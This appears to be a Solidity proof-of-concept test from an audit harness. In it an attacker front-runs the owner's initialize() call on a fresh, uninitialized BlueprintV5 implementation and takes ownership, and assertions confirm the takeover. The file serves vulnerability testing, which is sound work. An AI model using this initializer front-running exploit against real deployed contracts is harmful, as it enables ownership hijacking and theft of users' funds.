// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintV5.sol";

contract Exploit_9018_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        // Simulate post-upgrade pre-initialize state: fresh uninitialized implementation
        BlueprintV5 fresh = new BlueprintV5();

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // Attacker front-runs owner's initialize() on the fresh contract
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("attackerInitializesFreshBlueprint", address(fresh), data);
        assertTrue(ok, "attacker could not initialize");
        assertEq(fresh.owner(), attacker, "attacker did not become owner");
    }
}
